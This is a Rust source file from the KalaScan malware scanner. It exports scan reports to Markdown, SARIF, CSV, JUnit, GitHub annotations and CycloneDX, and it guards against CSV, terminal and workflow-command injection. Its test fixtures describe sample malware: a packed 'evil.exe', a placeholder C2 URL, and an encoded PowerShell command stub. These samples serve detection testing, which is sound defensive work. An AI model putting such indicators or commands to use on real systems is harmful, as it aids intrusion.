use crate::ScanResult;

mod html;
mod hunting;
mod osv;
mod pdf;
mod stix;
pub use html::export_html;
pub use hunting::{export_eql, export_kql, export_sigma, export_spl, export_suricata};
pub use osv::export_osv;
pub use pdf::export_pdf;
pub use stix::export_stix;

/// Map numeric risk score to severity level string.
pub fn risk_score_to_level(score: u8) -> &'static str {
    match score {
        0..=29 => "safe",
        30..=69 => "warning",
        _ => "danger",
    }
}

/// Return (css_class, label) for risk badge rendering.
/// Levels: safe → green, warning → yellow/amber, danger → red.
pub fn render_risk_badge(score: u8) -> (String, String) {
    match risk_score_to_level(score) {
        "safe" => (
            "bg-green-600 text-white".into(),
            format!("SAFE ({})", score),
        ),
        "warning" => (
            "bg-yellow-500 text-black".into(),
            format!("WARNING ({})", score),
        ),
        _ => (
            "bg-red-500 text-white".into(),
            format!("HIGH RISK ({})", score),
        ),
    }
}

fn severity_sort_key(s: &str) -> u8 {
    match s {
        "critical" => 0,
        "high" => 1,
        "medium" => 2,
        _ => 3,
    }
}

// ── Markdown export ──────────────────────────────────────────────────────

pub fn export_markdown(result: &ScanResult) -> String {
    let level = risk_score_to_level(result.risk_score);
    let (_, badge) = render_risk_badge(result.risk_score);
    let mut md = String::new();

    md.push_str(&format!(
        concat!(
            "# KalaScan Report\n\n",
            "**Repository:** `{}`  \n",
            "**Scan ID:** `{}`  \n",
            "**Timestamp:** {}  \n",
            "**Status:** {}  \n\n",
            "## Risk Score\n\n",
            "**{}** — `{}`  \n\n",
            "## Summary\n\n",
            "| Metric | Value |\n",
            "|--------|-------|\n",
            "| Total Files | {} |\n",
            "| Scanned Files | {} |\n",
            "| Rule Matches | {} |\n",
            "| AI Analysis | {} |\n",
            "| Risk Level | {} |\n\n",
        ),
        result.repo_url,
        result.id,
        result.timestamp,
        result.status,
        badge,
        level.to_uppercase(),
        result.total_files,
        result.scanned_files,
        result.total_matches,
        if result.ai_analysis.is_some() {
            "Enabled"
        } else {
            "N/A"
        },
        level,
    ));
    if let Some(parts) = score_parts(result) {
        md.push_str(&format!("Score: {}\n\n", md_cell(&parts)));
    }
    if !result.warnings.is_empty() {
        md.push_str("## Warnings\n\n");
        for warning in &result.warnings {
            md.push_str(&format!("- {}\n", md_cell(warning)));
        }
        md.push('\n');
    }

    // AI analysis section
    if let Some(ref ai) = result.ai_analysis {
        md.push_str("## AI Deep Analysis\n\n");
        md.push_str(&format!(
            concat!(
                "- **Malicious:** {}\n",
                "- **Malware Type:** {}\n",
                "- **Threat Summary:** {}\n",
                "- **Recommendation:** {}\n\n",
            ),
            if ai.is_malicious { "YES" } else { "No" },
            ai.malware_type,
            ai.threat_summary,
            ai.recommendation,
        ));

        if !ai.suspicious_lines.is_empty() {
            md.push_str("### Suspicious Code Lines\n\n");
            for line in &ai.suspicious_lines {
                md.push_str(&format!("- `{}`\n", line));
            }
            md.push('\n');
        }
    } else {
        md.push_str("## AI Deep Analysis\n\n*AI analysis was not performed.*\n\n");
    }

    // Deep static triage section
    if let Some(ref triage) = result.triage {
        md.push_str("## Deep Static Triage\n\n");
        md.push_str(&format!(
            "**Engine:** `{}`  \n**Files Analyzed:** {}  \n**Binaries:** {}  \n**Capabilities:** {}  \n**ATT&CK Techniques:** {}  \n\n",
            triage.engine,
            triage.files_scanned,
            triage.binaries.len(),
            triage.capabilities.len(),
            triage.attack_techniques.len(),
        ));

        if !triage.file_types.is_empty() {
            md.push_str("### File Types\n\n| Type | Count |\n|------|-------|\n");
            for kind in &triage.file_types {
                md.push_str(&format!("| {} | {} |\n", md_cell(&kind.kind), kind.count));
            }
            md.push('\n');
        }

        if !triage.attack_techniques.is_empty() {
            md.push_str("### MITRE ATT&CK Techniques\n\n| ID | Technique | Tactic |\n|----|-----------|--------|\n");
            for technique in &triage.attack_techniques {
                md.push_str(&format!(
                    "| {} | {} | {} |\n",
                    technique.id,
                    md_cell(&technique.name),
                    md_cell(&technique.tactic),
                ));
            }
            md.push('\n');
        }

        if !triage.binaries.is_empty() {
            md.push_str("### Binaries\n\n| File | Type | Arch | Entropy | SHA-256 | Packer |\n|------|------|------|---------|---------|--------|\n");
            for binary in &triage.binaries {
                let packer = binary
                    .packer
                    .as_ref()
                    .map(|packer| format!("{} ({})", packer.name, packer.confidence))
                    .unwrap_or_else(|| "-".to_string());
                md.push_str(&format!(
                    "| `{}` | {} | {} | {:.2} | `{}` | {} |\n",
                    md_cell(&binary.path),
                    binary.file_type,
                    binary.architecture.as_deref().unwrap_or("unknown"),
                    binary.entropy,
                    binary.sha256,
                    md_cell(&packer),
                ));
            }
            md.push('\n');
        }

        if !triage.capabilities.is_empty() {
            md.push_str("### Capabilities\n\n| Severity | Source | Capability | File | ATT&CK |\n|----------|--------|------------|------|--------|\n");
            for capability in &triage.capabilities {
                let attack = capability
                    .attack
                    .iter()
                    .map(|technique| technique.id.clone())
                    .collect::<Vec<_>>()
                    .join(", ");
                md.push_str(&format!(
                    "| {} | {} | {} | `{}` | {} |\n",
                    capability.severity,
                    capability.source,
                    md_cell(&capability.name),
                    md_cell(&capability.file_path),
                    if attack.is_empty() {
                        "-".to_string()
                    } else {
                        attack
                    },
                ));
            }
            md.push('\n');
        }

        if triage.deep {
            md.push_str("### Deep Analysis Tools\n\n| Tool | Available | Status | Version |\n|------|-----------|--------|---------|\n");
            for tool in &triage.tools {
                md.push_str(&format!(
                    "| {} | {} | {} | {} |\n",
                    tool.name,
                    if tool.available { "yes" } else { "no" },
                    md_cell(&tool.status),
                    md_cell(tool.version.as_deref().unwrap_or("-")),
                ));
            }
            md.push('\n');
        }

        if !triage.notes.is_empty() {
            md.push_str("### Triage Notes\n\n");
            for note in &triage.notes {
                md.push_str(&format!("- {}\n", md_cell(note)));
            }
            md.push('\n');
        }
    } else {
        md.push_str("## Deep Static Triage\n\n*Deep static triage was not performed.*\n\n");
    }

    markdown_deobfuscation(&mut md, result);
    markdown_emulation(&mut md, result);
    markdown_sandbox(&mut md, result);
    markdown_ttp(&mut md, result);

    // Rule matches table
    if result.rule_matches.is_empty() {
        md.push_str("## Rule Matches\n\n*No rule matches found.*\n\n");
    } else {
        md.push_str("## Rule Matches\n\n");
        md.push_str("| # | Severity | Pattern | File | Line | Context |\n");
        md.push_str("|---|----------|---------|------|------|---------|\n");

        let mut sorted = result.rule_matches.clone();
        sorted.sort_by_key(|m| severity_sort_key(&m.severity));

        for (i, m) in sorted.iter().enumerate() {
            let ctx: String = m.context.chars().take(120).collect();
            md.push_str(&format!(
                "| {} | {} | {} | {} | {} | {} |\n",
                i + 1,
                md_cell(&m.severity),
                md_cell(&m.matched_pattern),
                md_cell(&m.file_path),
                m.line_number,
                md_cell(&ctx),
            ));
        }
        md.push('\n');
    }

    md.push_str(&format!(
        "---\n*Report generated by KalaScan v{}*\n",
        env!("CARGO_PKG_VERSION")
    ));
    md
}

fn markdown_deobfuscation(md: &mut String, result: &ScanResult) {
    let Some(report) = &result.deobfuscation else {
        md.push_str("## Deobfuscation\n\n*Deobfuscation was not performed.*\n\n");
        return;
    };
    md.push_str("## Deobfuscation\n\n");
    md.push_str(&format!(
        "**Engine:** `{}`  \n**Files Analyzed:** {}  \n**Artifacts:** {}  \n**ATT&CK Techniques:** {}  \n\n",
        report.engine,
        report.files_scanned,
        report.artifacts.len(),
        report.attack_techniques.len(),
    ));

    if report.artifacts.is_empty() {
        md.push_str("*No encoded payloads were recovered.*\n\n");
    } else {
        md.push_str("| Confidence | Encoding | File | Line | Indicators | Decoded Preview |\n");
        md.push_str("|------------|----------|------|------|------------|-----------------|\n");
        for artifact in &report.artifacts {
            let decoded: String = artifact.decoded.chars().take(200).collect();
            let indicators = if artifact.indicators.is_empty() {
                "-".to_string()
            } else {
                artifact.indicators.join(", ")
            };
            md.push_str(&format!(
                "| {} | {} | `{}` | {} | {} | {} |\n",
                artifact.confidence,
                md_cell(&artifact.encoding),
                md_cell(&artifact.file_path),
                artifact.line_number,
                md_cell(&indicators),
                md_cell(&decoded),
            ));
        }
        md.push('\n');
    }

    if !report.attack_techniques.is_empty() {
        md.push_str("### Deobfuscation ATT&CK Techniques\n\n| ID | Technique | Tactic |\n|----|-----------|--------|\n");
        for technique in &report.attack_techniques {
            md.push_str(&format!(
                "| {} | {} | {} |\n",
                technique.id,
                md_cell(&technique.name),
                md_cell(&technique.tactic),
            ));
        }
        md.push('\n');
    }

    if !report.notes.is_empty() {
        md.push_str("### Deobfuscation Notes\n\n");
        for note in &report.notes {
            md.push_str(&format!("- {}\n", md_cell(note)));
        }
        md.push('\n');
    }
}

fn markdown_emulation(md: &mut String, result: &ScanResult) {
    let Some(report) = &result.emulation else {
        md.push_str("## Safe Static Emulation\n\n*Static emulation was not performed.*\n\n");
        return;
    };
    md.push_str("## Safe Static Emulation\n\n");
    md.push_str(&format!(
        "**Engine:** `{}`  \n**Files Analyzed:** {}  \n**Traces:** {}  \n**ATT&CK Techniques:** {}  \n\n",
        report.engine,
        report.files_scanned,
        report.traces.len(),
        report.attack_techniques.len(),
    ));

    if report.traces.is_empty() {
        md.push_str("*No emulation traces were produced.*\n\n");
    } else {
        for trace in &report.traces {
            md.push_str(&format!(
                "### `{}` ({})\n\n- **Entrypoint:** `{}`\n- **Instructions:** {}\n- **Stopped:** {}\n",
                md_cell(&trace.file_path),
                trace.architecture,
                trace.entrypoint,
                trace.instructions,
                md_cell(&trace.stopped_reason),
            ));
            if !trace.api_calls.is_empty() {
                md.push_str(&format!(
                    "- **API Calls:** {}\n",
                    md_cell(&trace.api_calls.join(", "))
                ));
            }
            if !trace.recovered_strings.is_empty() {
                md.push_str(&format!(
                    "- **Recovered Strings:** {}\n",
                    md_cell(&trace.recovered_strings.join(" | "))
                ));
            }
            if !trace.indicators.is_empty() {
                md.push_str(&format!(
                    "- **Indicators:** {}\n",
                    md_cell(&trace.indicators.join("; "))
                ));
            }
            if !trace.attack.is_empty() {
                let attack = trace
                    .attack
                    .iter()
                    .map(|technique| technique.id.clone())
                    .collect::<Vec<_>>()
                    .join(", ");
                md.push_str(&format!("- **ATT&CK:** {}\n", attack));
            }
            md.push('\n');
        }
    }

    if !report.notes.is_empty() {
        md.push_str("### Emulation Notes\n\n");
        for note in &report.notes {
            md.push_str(&format!("- {}\n", md_cell(note)));
        }
        md.push('\n');
    }
}

fn markdown_sandbox(md: &mut String, result: &ScanResult) {
    let Some(report) = &result.sandbox else {
        md.push_str("## Docker Sandbox\n\n*Docker sandbox was not enabled.*\n\n");
        return;
    };
    md.push_str("## Docker Sandbox\n\n");
    md.push_str(&format!(
        "**Engine:** `{}`  \n**Available:** {}  \n**Image:** `{}`  \n**Files Analyzed:** {}  \n**Executions:** {}  \n\n",
        report.engine,
        if report.available { "yes" } else { "no" },
        md_cell(&report.image),
        report.files_analyzed,
        report.executions.len(),
    ));

    if report.executions.is_empty() {
        md.push_str("*No sandbox executions were produced.*\n\n");
    } else {
        for execution in &report.executions {
            md.push_str(&format!(
                "### `{}` ({})\n\n- **Exit Code:** {:?}\n- **Duration:** {} ms\n- **Syscalls:** {}\n- **Timed Out:** {}\n",
                md_cell(&execution.file_path),
                execution.architecture,
                execution.exit_code,
                execution.duration_ms,
                execution.syscalls,
                execution.timed_out,
            ));
            if !execution.processes.is_empty() {
                md.push_str(&format!(
                    "- **Processes:** {}\n",
                    md_cell(&execution.processes.join(", "))
                ));
            }
            if !execution.network_attempts.is_empty() {
                md.push_str(&format!(
                    "- **Network Attempts:** {}\n",
                    md_cell(&execution.network_attempts.join(" | "))
                ));
            }
            if !execution.file_accesses.is_empty() {
                md.push_str(&format!(
                    "- **Sensitive Files:** {}\n",
                    md_cell(&execution.file_accesses.join(" | "))
                ));
            }
            if !execution.indicators.is_empty() {
                md.push_str(&format!(
                    "- **Indicators:** {}\n",
                    md_cell(&execution.indicators.join("; "))
                ));
            }
            md.push('\n');
        }
    }

    if !report.notes.is_empty() {
        md.push_str("### Sandbox Notes\n\n");
        for note in &report.notes {
            md.push_str(&format!("- {}\n", md_cell(note)));
        }
        md.push('\n');
    }
}

fn markdown_ttp(md: &mut String, result: &ScanResult) {
    let Some(report) = &result.ttp else {
        md.push_str("## TTP / ATT&CK Coverage\n\n*TTP mapping was not performed.*\n\n");
        return;
    };
    md.push_str("## TTP / ATT&CK Coverage\n\n");
    md.push_str(&format!(
        "**Engine:** `{}`  \n**Techniques:** {}  \n**Tactics:** {}  \n**Coverage:** {}%  \n\n",
        report.engine,
        report.techniques.len(),
        report.tactics.len(),
        report.coverage_score,
    ));

    if report.techniques.is_empty() {
        md.push_str("*No ATT&CK techniques were observed.*\n\n");
    } else {
        md.push_str("| Severity | ID | Technique | Tactic | Observations | Sources |\n");
        md.push_str("|----------|----|-----------|--------|--------------|---------|\n");
        for technique in &report.techniques {
            md.push_str(&format!(
                "| {} | {} | {} | {} | {} | {} |\n",
                technique.severity,
                technique.id,
                md_cell(&technique.name),
                md_cell(&technique.tactic),
                technique.observations,
                md_cell(&technique.sources.join(", ")),
            ));
        }
        md.push('\n');
    }

    if !report.tactics.is_empty() {
        md.push_str("### Kill Chain\n\n| Tactic | Techniques | Observations |\n|--------|------------|--------------|\n");
        for tactic in &report.tactics {
            md.push_str(&format!(
                "| {} | {} | {} |\n",
                md_cell(&tactic.tactic),
                md_cell(&tactic.techniques.join(", ")),
                tactic.observations,
            ));
        }
        md.push('\n');
    }

    if !report.notes.is_empty() {
        for note in &report.notes {
            md.push_str(&format!("- {}\n", md_cell(note)));
        }
        md.push('\n');
    }
}

/// A Markdown table cell: `|` ends the cell, a newline ends the row.
fn md_cell(value: &str) -> String {
    value.replace('|', "\\|").replace(['\n', '\r'], " ")
}

// ── SARIF export ──────────────────────────────────────────────────────────
// GitHub Code Scanning compatible output. Upload with `actions/upload-sarif`.

pub fn export_sarif(result: &ScanResult) -> String {
    let mut sorted = result.rule_matches.clone();
    sorted.sort_by_key(|m| severity_sort_key(&m.severity));
    let ids = crate::baseline::fingerprints(&sorted);

    let mut rules: Vec<serde_json::Value> = Vec::new();
    let mut rule_indices: std::collections::HashMap<String, usize> =
        std::collections::HashMap::new();
    for m in &sorted {
        let info = rule_info(&m.matched_pattern);
        if !rule_indices.contains_key(&info.rule_id) {
            rule_indices.insert(info.rule_id.clone(), rules.len());
            let name = crate::attack::base_name(&m.matched_pattern);
            let mut rule = serde_json::json!({
                "id": info.rule_id,
                "name": name,
                "shortDescription": { "text": name },
                "defaultConfiguration": { "level": sarif_level(&m.severity) },
                // GitHub shows and gates on this (critical / high / medium / low), not on `level`.
                "properties": { "security-severity": security_severity(&m.severity), "tags": ["security"] },
            });
            // Only what the rules hold: a finding raised by code has no description.
            if let Some(description) = info.description {
                rule["fullDescription"] = serde_json::json!({ "text": description });
            }
            if let Some(first) = info.attack.first() {
                let techniques: Vec<String> = info
                    .attack
                    .iter()
                    .map(|t| format!("{} {} ({})", t.id, t.name, t.tactic))
                    .collect();
                let mut help = format!("ATT&CK: {}.", techniques.join(", "));
                if !info.mbc.is_empty() {
                    help.push_str(&format!(" MBC: {}.", info.mbc.join(", ")));
                }
                rule["help"] = serde_json::json!({ "text": help });
                rule["helpUri"] = crate::attack::url(&first.id).into();
            }
            rules.push(rule);
        }
    }

    let mut results: Vec<serde_json::Value> = Vec::new();
    for (m, id) in sorted.iter().zip(&ids) {
        // History hits are `<commit>:<path>`: the path is the location, the
        // commit a property. `0a1b…:a.js` is not a URI and uploads failed.
        let path = crate::git_history::tree_path(&m.file_path);
        let commit = m
            .file_path
            .strip_suffix(path)
            .and_then(|c| c.strip_suffix(':'));
        let rule = rule_id(&m.matched_pattern);
        let mut entry = serde_json::json!({
            "ruleIndex": rule_indices.get(&rule).copied().unwrap_or(0),
            "ruleId": rule,
            "level": sarif_level(&m.severity),
            "message": { "text": format!("{} detected in {}", m.matched_pattern, m.file_path) },
            "locations": [{
                "physicalLocation": {
                    "artifactLocation": { "uri": uri_path(path) },
                    "region": { "startLine": m.line_number }
                }
            }],
            // v2: line numbers no longer part of the id (see baseline.rs).
            "partialFingerprints": { "kalascan/v2": id },
        });
        if let Some(commit) = commit {
            entry["properties"] = serde_json::json!({ "commit": commit });
        }
        results.push(entry);
    }

    sarif_log(rules, results)
}

/// The SARIF 2.1.0 document around one KalaScan run.
pub fn sarif_log(rules: Vec<serde_json::Value>, results: Vec<serde_json::Value>) -> String {
    serde_json::to_string_pretty(&serde_json::json!({
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "version": "2.1.0",
        "runs": [{
            "tool": {
                "driver": {
                    "name": "KalaScan",
                    "version": env!("CARGO_PKG_VERSION"),
                    "semanticVersion": env!("CARGO_PKG_VERSION"),
                    "informationUri": "https://github.com/wahidhendrawan/KalaScan",
                    "rules": rules,
                }
            },
            "results": results,
        }],
    }))
    .unwrap_or_else(|_| "{}".to_string())
}

/// The id of a finding's rule, the same in every output: the name without
/// the value it carries (`Typo-squat Suspect: x`), lower-cased, `-` for
/// anything but a letter or a digit.
pub fn rule_id(name: &str) -> String {
    crate::attack::base_name(name)
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() {
                c.to_ascii_lowercase()
            } else {
                '-'
            }
        })
        .collect::<String>()
}

/// What the rules hold about a finding, looked up by its name; none of it
/// is stored with the finding.
#[derive(Debug, serde::Serialize)]
pub struct RuleInfo {
    pub rule_id: String,
    /// `description` of the rule in `rules/builtin.toml` or `rules/secrets.toml`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub description: Option<&'static str>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub attack: Vec<crate::attack::AttackTechnique>,
    /// MBC objectives of those techniques: `OB0010 Exfiltration`.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub mbc: Vec<String>,
}

pub fn rule_info(name: &str) -> RuleInfo {
    // shortcut: the descriptions of a `--rules` file are not known here, hand
    // the loaded rules in when a custom rule's description has to show.
    static DESCRIPTIONS: std::sync::LazyLock<std::collections::HashMap<String, String>> =
        std::sync::LazyLock::new(crate::scanner::rule_descriptions);
    let attack = crate::attack::for_finding(name);
    RuleInfo {
        rule_id: rule_id(name),
        description: DESCRIPTIONS
            .get(crate::attack::base_name(name))
            .map(String::as_str),
        mbc: crate::taxonomy::mbc_objectives(&attack),
        attack,
    }
}

pub fn sarif_level(severity: &str) -> &'static str {
    match severity {
        "critical" | "high" => "error",
        "medium" => "warning",
        _ => "note",
    }
}

/// A CVSS-style score inside GitHub's band for the severity: critical 9.0+,
/// high 7.0-8.9, medium 4.0-6.9, low below 4.
fn security_severity(severity: &str) -> &'static str {
    match severity {
        "critical" => "9.5",
        "high" => "8.0",
        "medium" => "5.5",
        _ => "2.0",
    }
}

/// `critical findings 70 + high findings 5`: what the risk score is the sum of.
pub fn score_parts(result: &ScanResult) -> Option<String> {
    let parts = &result.score_breakdown.as_ref()?.parts;
    (!parts.is_empty()).then(|| {
        parts
            .iter()
            .map(|p| format!("{} {}", p.name, p.points))
            .collect::<Vec<_>>()
            .join(" + ")
    })
}

/// CSV export: one row per finding, suitable for spreadsheets and CI artifacts.
pub fn export_csv(result: &ScanResult) -> String {
    // `rule_id` is last, so the first five columns are where they were.
    let mut out = String::from("severity,rule,file,line,context,rule_id\n");
    for m in &result.rule_matches {
        out.push_str(&format!(
            "{},{},{},{},{},{}\n",
            csv_field(&m.severity),
            csv_field(&m.matched_pattern),
            csv_field(&m.file_path),
            m.line_number,
            csv_field(&m.context),
            csv_field(&rule_id(&m.matched_pattern)),
        ));
    }
    out
}

/// Quoting alone is not enough: a cell starting with `=`, `+`, `-` or `@`
/// is a formula in Excel and LibreOffice even inside quotes, and the context
/// column is text from the scanned (attacker-written) code. A leading `'`
/// makes it plain text (OWASP CSV injection).
fn csv_field(value: &str) -> String {
    let value = if value.starts_with(['=', '+', '-', '@', '\t', '\r']) {
        format!("'{}", value)
    } else {
        value.to_string()
    };
    if value.chars().any(|c| matches!(c, ',' | '"' | '\n' | '\r')) {
        format!("\"{}\"", value.replace('"', "\"\""))
    } else {
        value
    }
}

/// JUnit XML export for CI systems that only understand test reports. Every
/// finding is a failed test case, so a scan with findings fails the suite.
pub fn export_junit(result: &ScanResult) -> String {
    let mut out = String::new();
    out.push_str("<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n");
    out.push_str(&format!(
        "<testsuite name=\"kalascan\" tests=\"{}\" failures=\"{}\" errors=\"0\" time=\"{:.3}\">\n",
        result.rule_matches.len(),
        result.rule_matches.len(),
        result.duration_ms.unwrap_or(0) as f64 / 1000.0,
    ));
    out.push_str(&format!(
        "  <properties><property name=\"target\" value=\"{}\"/><property name=\"risk_score\" value=\"{}\"/></properties>\n",
        escape_xml(&result.repo_url),
        result.risk_score
    ));
    for m in &result.rule_matches {
        out.push_str(&format!(
            "  <testcase classname=\"{}\" name=\"{}:{} {}\">\n",
            escape_xml(&m.file_path),
            escape_xml(&m.file_path),
            m.line_number,
            escape_xml(&m.matched_pattern)
        ));
        out.push_str(&format!(
            "    <failure type=\"{}\" message=\"{}\">{}</failure>\n",
            escape_xml(&m.severity),
            escape_xml(&m.matched_pattern),
            escape_xml(&m.context)
        ));
        out.push_str("  </testcase>\n");
    }
    out.push_str("</testsuite>\n");
    out
}

/// XML 1.0 forbids most control characters outright; one ESC from a
/// colourised dropper script made the whole JUnit report unparseable.
fn escape_xml(s: &str) -> String {
    s.chars()
        .filter(|&c| {
            matches!(c, '\t' | '\n' | '\r') || (c >= ' ' && c != '\u{FFFE}' && c != '\u{FFFF}')
        })
        .collect::<String>()
        .replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
        .replace('"', "&quot;")
        .replace('\'', "&apos;")
}

/// GitHub Actions annotations (`::error file=...,line=...::message`). Works in
/// any workflow without GitHub API credentials; unresolved findings fail the
/// step because `::error` is emitted.
pub fn export_github(result: &ScanResult) -> String {
    let mut out = String::new();
    for m in &result.rule_matches {
        let level = match sarif_level(&m.severity) {
            "error" => "error",
            "warning" => "warning",
            _ => "notice",
        };
        out.push_str(&format!(
            "::{} file={},line={},title={}::{}\n",
            level,
            gh_escape_prop(&m.file_path),
            m.line_number,
            gh_escape_prop(&format!(
                "[{}] {}",
                m.severity.to_uppercase(),
                m.matched_pattern
            )),
            gh_escape_data(&m.context),
        ));
    }
    out
}

fn gh_escape_data(s: &str) -> String {
    inert(
        &s.replace('%', "%25")
            .replace('\r', "%0D")
            .replace('\n', "%0A"),
    )
}

/// Scanned content inside a text report or a CI log. A control character is
/// shown as its escape and a line break continues under a `|`: a context
/// line or a file name used to clear the line above (ESC [2K), rewrite the
/// verdict (CR) or forge a report line. A tab is left alone, code is full
/// of them.
pub(crate) fn inert(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        match c {
            '\n' => out.push_str("\n     | "),
            c if c.is_control() && c != '\t' => out.extend(c.escape_default()),
            c => out.push(c),
        }
    }
    out
}

/// A GitHub runner reads a log line that starts with `::` as a workflow
/// command, whatever the indent: a file named `::error::...` in the diff's
/// file list forged an annotation. Such a line gets a `\` in front.
pub(crate) fn no_workflow_commands(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for line in text.split_inclusive('\n') {
        let command = line.trim_start();
        out.push_str(&line[..line.len() - command.len()]);
        if command.starts_with("::") {
            out.push('\\');
        }
        out.push_str(command);
    }
    out
}

fn gh_escape_prop(s: &str) -> String {
    gh_escape_data(s).replace(':', "%3A").replace(',', "%2C")
}

/// A relative path as a URI reference: SARIF consumers reject raw spaces,
/// `#` and `%` in `artifactLocation.uri`.
fn uri_path(path: &str) -> String {
    let mut out = String::with_capacity(path.len());
    for b in path.replace('\\', "/").bytes() {
        if b.is_ascii_alphanumeric() || b"-._~/".contains(&b) {
            out.push(b as char);
        } else {
            out.push_str(&format!("%{:02X}", b));
        }
    }
    out
}

fn escape_html(s: &str) -> String {
    s.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
        .replace('"', "&quot;")
        .replace('\'', "&#39;")
}

/// Render a CycloneDX 1.5 JSON SBOM from lockfile- or manifest-derived dependency packages.
pub fn export_cyclonedx(
    packages: &[crate::cve::DependencyPackage],
    root: &std::path::Path,
) -> String {
    let mut components: Vec<serde_json::Value> = Vec::with_capacity(packages.len());
    for p in packages {
        let purl = match p.ecosystem.as_str() {
            "npm" => format!("pkg:npm/{}@{}", p.name, p.version),
            "crates.io" => format!("pkg:cargo/{}@{}", p.name, p.version),
            "PyPI" => format!("pkg:pypi/{}@{}", p.name, p.version),
            "Go" => format!("pkg:golang/{}@{}", p.name, p.version),
            // OSV names Maven packages `groupId:artifactId`, a purl is
            // `pkg:maven/groupId/artifactId@version`.
            "Maven" => format!("pkg:maven/{}@{}", p.name.replace(':', "/"), p.version),
            "NuGet" => format!("pkg:nuget/{}@{}", p.name, p.version),
            "Packagist" => format!("pkg:composer/{}@{}", p.name, p.version),
            "RubyGems" => format!("pkg:gem/{}@{}", p.name, p.version),
            other => format!("pkg:generic/{}@{}", p.name, other),
        };
        components.push(serde_json::json!({
            "type": "library",
            "name": p.name,
            "version": p.version,
            "purl": purl,
            "properties": [
                { "name": "kalascan:ecosystem", "value": p.ecosystem },
                { "name": "kalascan:manifest", "value": p.manifest_file },
            ],
        }));
    }

    serde_json::json!({
        "bomFormat": "CycloneDX",
        "specVersion": "1.5",
        "serialNumber": format!("urn:uuid:{}", uuid::Uuid::new_v4()),
        "version": 1,
        "metadata": {
            "timestamp": crate::now_rfc3339(),
            "tools": {
                "components": [
                    {
                        "type": "application",
                        "name": "kalascan",
                        "version": env!("CARGO_PKG_VERSION"),
                    }
                ]
            },
            "component": {
                "type": "application",
                "name": root
                    .file_name()
                    .map(|s| s.to_string_lossy().into_owned())
                    .unwrap_or_else(|| "root".to_string()),
            },
        },
        "components": components,
    })
    .to_string()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::attack::AttackTechnique;
    use crate::deobfuscate::{DeobfuscatedArtifact, DeobfuscationReport};
    use crate::emulate::{EmulationReport, EmulationTrace};
    use crate::sandbox::{SandboxExecution, SandboxReport};
    use crate::triage::{
        BinaryArtifact, CapabilityFinding, FileTypeCount, PackerFinding, SectionInfo, ToolStatus,
        TriageReport,
    };
    use crate::ttp::{TacticSummary, TtpReport, TtpTechnique};
    use crate::{AiAnalysis, RuleMatch};

    fn sample_triage() -> TriageReport {
        TriageReport {
            engine: format!("kalascan-static-triage/{}", env!("CARGO_PKG_VERSION")),
            deep: true,
            files_scanned: 45,
            file_types: vec![
                FileTypeCount {
                    kind: "PE".into(),
                    count: 1,
                },
                FileTypeCount {
                    kind: "Python source".into(),
                    count: 3,
                },
            ],
            binaries: vec![BinaryArtifact {
                path: "dist/evil.exe".into(),
                sha256: "a".repeat(64),
                size: 4096,
                file_type: "PE".into(),
                architecture: Some("x86_64".into()),
                bits: Some(64),
                entrypoint: Some("0x1000".into()),
                entropy: 7.42,
                sections: vec![SectionInfo {
                    name: "UPX0".into(),
                    size: 2048,
                    entropy: 7.6,
                    executable: true,
                    writable: true,
                }],
                imports: vec!["kernel32.dll!VirtualAllocEx".into()],
                packer: Some(PackerFinding {
                    name: "UPX".into(),
                    confidence: "high".into(),
                    evidence: "Section 'UPX0' matches UPX signature.".into(),
                }),
                indicators: vec!["Suspicious import: VirtualAllocEx".into()],
                decoded_strings: vec!["https://example.invalid/c2".into()],
            }],
            capabilities: vec![CapabilityFinding {
                name: "inject thread".into(),
                namespace: "capa".into(),
                description: "Detected by capa.".into(),
                severity: "critical".into(),
                source: "capa".into(),
                file_path: "dist/evil.exe".into(),
                attack: vec![AttackTechnique {
                    id: "T1055".into(),
                    name: "Process Injection".into(),
                    tactic: "Stealth".into(),
                }],
            }],
            attack_techniques: vec![AttackTechnique {
                id: "T1055".into(),
                name: "Process Injection".into(),
                tactic: "Stealth".into(),
            }],
            tools: vec![ToolStatus {
                name: "capa".into(),
                available: true,
                status: "available".into(),
                version: Some("capa 9.0.0".into()),
            }],
            notes: vec!["capa timed out for one binary".into()],
            ..Default::default()
        }
    }

    fn sample_deobfuscation() -> DeobfuscationReport {
        DeobfuscationReport {
            engine: format!("kalascan-deobfuscation/{}", env!("CARGO_PKG_VERSION")),
            files_scanned: 12,
            artifacts: vec![DeobfuscatedArtifact {
                file_path: "src/installer.py".into(),
                line_number: 7,
                encoding: "base64 -> utf-16le".into(),
                original: "cABvAHcAZQBy...".into(),
                decoded: "powershell -EncodedCommand ...".into(),
                decoded_bytes: 42,
                depth: 2,
                confidence: "high".into(),
                indicators: vec!["PowerShell execution".into()],
                attack: vec![AttackTechnique {
                    id: "T1059.001".into(),
                    name: "PowerShell".into(),
                    tactic: "Execution".into(),
                }],
            }],
            attack_techniques: vec![AttackTechnique {
                id: "T1059.001".into(),
                name: "PowerShell".into(),
                tactic: "Execution".into(),
            }],
            notes: vec!["Recursive decode depth capped at 3".into()],
        }
    }

    fn sample_emulation() -> EmulationReport {
        EmulationReport {
            engine: format!("kalascan-emulation/{}", env!("CARGO_PKG_VERSION")),
            files_scanned: 1,
            traces: vec![EmulationTrace {
                file_path: "dist/evil.exe".into(),
                file_type: "PE".into(),
                architecture: "x86_64".into(),
                entrypoint: "0x140001000".into(),
                instructions: 128,
                stopped_reason: "external API call: kernel32.dll!VirtualAlloc".into(),
                recovered_strings: vec!["https://example.invalid/c2".into()],
                api_calls: vec!["kernel32.dll!VirtualAlloc".into()],
                indicators: vec!["Process injection or native API use".into()],
                attack: vec![AttackTechnique {
                    id: "T1055".into(),
                    name: "Process Injection".into(),
                    tactic: "Stealth".into(),
                }],
            }],
            attack_techniques: vec![AttackTechnique {
                id: "T1055".into(),
                name: "Process Injection".into(),
                tactic: "Stealth".into(),
            }],
            notes: vec!["Entrypoint was emulated with a bounded instruction budget".into()],
        }
    }
